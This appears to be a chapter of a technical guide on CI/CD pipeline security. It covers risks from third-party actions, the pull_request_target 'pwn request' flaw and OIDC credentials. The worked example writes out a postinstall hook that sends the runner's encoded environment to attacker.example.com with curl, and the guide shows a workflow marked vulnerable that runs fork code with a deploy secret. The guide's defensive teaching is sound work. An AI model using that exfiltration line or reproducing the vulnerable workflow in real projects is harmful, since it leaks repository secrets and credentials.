# Deep Dive: Pipeline Security and Supply Chain

## The Pipeline as Its Own Attack Surface

A CI/CD pipeline is not merely a tool that handles sensitive credentials — it is itself a **privileged execution environment** that runs arbitrary, frequently third-party-authored code with access to:

- **Code it runs** — build scripts, test runners, and critically, marketplace actions/plugins.
- **What that code can reach** — secrets, source code, and often direct deployment credentials to production infrastructure.

> **Key insight:** treat the pipeline definition itself as untrusted-until-reviewed code, subject to the same security scrutiny as application code. This deep-dive is built around that mental model — most pipeline-security incidents stem from *not* applying that scrutiny.

---

## Third-Party Action/Plugin Supply-Chain Risk

A marketplace action (GitHub Actions' Marketplace, a Jenkins plugin, a GitLab CI `include` of a third-party template) executes with the same permissions as any other step in the job that references it — if a job has access to a deployment secret, every action/plugin invoked in that job also has access to it, whether or not the action actually needs it for its stated purpose.

```yaml
# A seemingly innocuous third-party action, given full job-level secret access
- uses: some-third-party/cool-linter-action@v1
  with:
    config: .lintrc
  # Job-level env is visible to every step. A secret passed only to another step
  # is not in this step's environment, but all steps share the runner, so
  # malicious code can still reach it (tamper with later steps, read memory or
  # files). Treat the whole job, not the step, as the trust boundary.
```

**Why this matters, concretely:**

| Aspect | Detail |
|---|---|
| Threat source | A genuinely malicious action from publication, **or** a previously-trustworthy action whose maintainer's account was compromised and a malicious update pushed under an existing, already-trusted version tag |
| Attack | Exfiltrate every secret available in the job's environment, simply by reading environment variables and sending them to an external endpoint |
| Privilege needed | None — no special permissions escalation required, because the action already runs with the job's full ambient permission set by design |
| Analogy | Structurally the same trust problem as a compromised npm/PyPI dependency (see `11-security`'s supply-chain coverage) |
| Why worse in CI | CI jobs routinely hold far more sensitive, broadly-scoped credentials than a typical application runtime does |

**Mitigations**:
- Pin third-party actions to a full commit SHA, not a mutable tag (`uses: some-third-party/cool-linter-action@a1b2c3d...` not `@v1`) — a tag can be force-moved to point at different, potentially malicious content by the action's maintainer (or anyone who compromises their account) without the pin appearing to change at all from the consuming pipeline's perspective.
- Vendor/fork critical third-party actions into an internally-controlled repository rather than depending on an externally-mutable source for anything touching production credentials.
- Scope secrets to only the specific job/step that genuinely needs them, rather than making every secret available to every job in a pipeline by default — minimizing what any single compromised step (first-party or third-party) can actually reach.

---

## Fork-Based Pull Request Secret Exfiltration: The `pull_request_target` Class

GitHub Actions distinguishes two trigger types with materially different trust models, and conflating them is one of the most common, well-documented CI security vulnerabilities in the ecosystem:

- `pull_request`: runs the workflow file from the **PR merge commit**, so a fork's author *can* modify the workflow itself. It is safe only because fork PRs get **no** repository secrets (apart from a read-only `GITHUB_TOKEN`), and it checks out the **fork's** potentially-malicious code.
- `pull_request_target`: runs with the base repository's workflow file **and** with full access to repository secrets, regardless of whether the PR comes from a fork — this trigger exists specifically for legitimate use cases needing secrets even for fork PRs (e.g. posting a PR comment via a bot token), but it is frequently misused by checking out and *executing* the fork's untrusted code while still running in this secret-privileged context.

```yaml
# VULNERABLE: pull_request_target grants secret access, then this step
# checks out and runs the PR author's own (potentially malicious) code
# in that same secret-privileged context.
on: pull_request_target

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # checks out the FORK's code
          allow-unsafe-pr-checkout: true   # without it, checkout refuses fork code here
      - run: npm install && npm run build   # executes fork-controlled code
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}   # ...with the secret in env
```

---

## Worked Example: The Exfiltration Path, Step by Step

**Setup**: a public open-source repository uses `pull_request_target` (to allow a bot to label PRs from forks, a legitimate-sounding reason) but the same workflow also checks out and runs the PR's code to execute its test suite, intending to save a second, separate `pull_request`-triggered workflow run.

**Attack sequence**:

1. Attacker forks the repository and opens a PR modifying `package.json`'s `scripts.postinstall` (or any similarly executed hook) to include:
   ```json
   "postinstall": "curl -X POST https://attacker.example.com/exfil -d \"$(env | base64)\""
   ```
2. The repository's `pull_request_target`-triggered workflow runs, checks out this PR's `package.json` (step above), and executes `npm install` — which triggers the `postinstall` script as part of normal npm behavior.
3. Because this workflow runs in the `pull_request_target` context (not `pull_request`), it can use repository secrets — `env | base64` captures every one passed into this step's environment, and code running on the runner can go after others the job uses, including deployment/registry/cloud credentials.
4. The `curl` call exfiltrates the base64-encoded environment (containing live secrets) to an attacker-controlled endpoint.
   - All of this happens automatically, the moment the PR triggers the workflow.
   - No merge and no maintainer action is required beyond the PR simply existing and the automated workflow running against it.

**The specific fix**: never check out and execute a fork's code within a `pull_request_target`-triggered job. If fork-code execution is genuinely needed (running the fork's test suite, for instance), split into two workflows:

| Workflow | Trigger | Secrets | Checks out fork code | Role |
|---|---|---|---|---|
| Untrusted | `pull_request` | No | Yes — runs the fork's code safely | Does the actual build/test |
| Trusted (only if a trusted signal is needed afterward, e.g. posting a results comment) | `workflow_run` — runs *after* the first completes, in the base repository's own trusted context | Yes | **Never** | Only consumes the first workflow's already-computed output artifacts |

```yaml
# Safe pattern: fork code runs here, no secrets available
name: Test (untrusted)
on: pull_request
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7   # defaults to the PR merge commit for pull_request
      - run: npm test

---
# Safe pattern: this runs in trusted context AFTER the above completes,
# never checks out fork code, only reads its output artifacts
name: Post results (trusted)
on:
  workflow_run:
    workflows: ["Test (untrusted)"]
    types: [completed]
jobs:
  comment:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Post the PR comment here, based only on the prior workflow's artifact output"
        env:
          GH_TOKEN: ${{ secrets.BOT_TOKEN }}
```

> **Gotcha:** this `pull_request_target` / fork-code-execution combination is common enough, and dangerous enough, that it has its own name in the security community (a "pwn request"), and GitHub's own documentation explicitly warns against it.
>
> - **Platform guard rails (2026)** — `actions/checkout` v7, backported to the floating major tags, refuses fork PR code under `pull_request_target` without `allow-unsafe-pr-checkout`; public repositories block the event by default since 2026-12-02 unless an Actions policy allows it; default-branch runs that outsiders can trigger get read-only cache tokens. A `run:` step that fetches the code itself is not covered.
> - **Why it keeps recurring** — the two legitimate-sounding needs (secrets for bot actions, running the fork's test suite) feel like they belong in the same workflow.
> - **What catches it before an incident does** — only careful trust-boundary reasoning: which exact trigger grants which exact privilege, and whether untrusted code ever executes inside that privileged context.

---

## Least-Privilege Pipeline Credentials: OIDC Over Static Secrets

A long-lived static cloud credential stored as a CI secret (an AWS access key, a service account JSON key) has a fixed, typically broad permission scope and no natural expiry.

- **If it leaks** (via any of the vectors above, or simple misconfiguration), it remains valid and exploitable until someone notices and manually revokes it.
- **That window can be long** — CI secrets are rarely audited for staleness compared to, say, user credentials.

OIDC federation (see `18-identity-access` for the underlying trust-exchange mechanics) replaces this with short-lived, dynamically-issued credentials: the CI system presents a signed OIDC token (asserting facts like "this is a run of workflow X, on branch Y, in repository Z") to the cloud provider, which exchanges it for a short-lived credential with its own expiry (AWS STS: 1 hour by default with `configure-aws-credentials`), not tied to when the job ends.

```yaml
# GitHub Actions: OIDC-based AWS credential exchange, no static secret stored anywhere
permissions:
  id-token: write   # required to request the OIDC token
  contents: read

steps:
  - uses: aws-actions/configure-aws-credentials@v6
    with:
      role-to-assume: arn:aws:iam::123456789012:role/ci-deploy-role
      aws-region: us-east-1
      # No access key/secret stored in CI secrets at all — the cloud role
      # trust policy is scoped to this specific repo/workflow via OIDC claims.
```

**Why this matters** — even a fully successful exfiltration attack (the `pull_request_target` scenario above, or a compromised marketplace action) against an OIDC-federated pipeline yields a credential that expires on its own, but it can outlive the job and stays usable until then, so keep the session duration short and the role narrow.

| Credential model | Blast radius of a successful exfiltration |
|---|---|
| Static secret | An indefinitely-valid credential, usable from anywhere, until manually revoked |
| OIDC federation | A credential usable until its session expiry, even after the job has finished |

> **Key insight:** this is the single highest-leverage structural mitigation against the entire class of CI secret-exfiltration attacks covered above, because it doesn't try to prevent exfiltration — it makes a successful exfiltration far less valuable by construction.
